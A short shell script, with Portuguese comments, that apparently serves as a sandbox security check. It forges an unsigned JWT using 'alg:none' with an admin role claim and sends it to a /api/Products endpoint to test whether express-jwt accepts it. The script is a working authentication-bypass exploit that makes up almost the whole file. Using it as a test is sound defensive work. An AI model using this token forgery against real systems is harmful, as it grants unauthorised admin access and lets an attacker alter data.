#!/bin/sh
# G06 — gate isAuthorized() sem allowlist de algoritmo: forja token alg:none e
# passa pelo express-jwt sem login nem chave privada (jws/jwa aceitam 'none').
set -u

BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"

b64url() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }

HDR='{"typ":"JWT","alg":"none"}'
PAY='{"data":{"id":9999,"email":"attacker@evil.test","role":"admin"},"iat":1}'
TOKEN="$(b64url "$HDR").$(b64url "$PAY")."

echo "# Forged alg:none token (no login, no key): $TOKEN"
echo "# POST $BASE/api/Products with forged Bearer"

BODY='{"name":"G06-forged-none","description":"created via alg:none forgery","price":0.01}'
RESP="$(curl -s -o /tmp/g06.body -w '%{http_code}' \
  -X POST "$BASE/api/Products" \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  --data "$BODY")"

echo "# HTTP $RESP"
cat /tmp/g06.body
echo

if [ "$RESP" = "201" ]; then
  echo "# VULN: gate aceitou token forjado alg:none sem assinatura — produto criado"
  exit 0
fi
if [ "$RESP" = "401" ] || [ "$RESP" = "403" ]; then
  echo "# defesa resistiu (gate rejeitou token forjado)"
  exit 3
fi
echo "# resposta inesperada"
exit 1
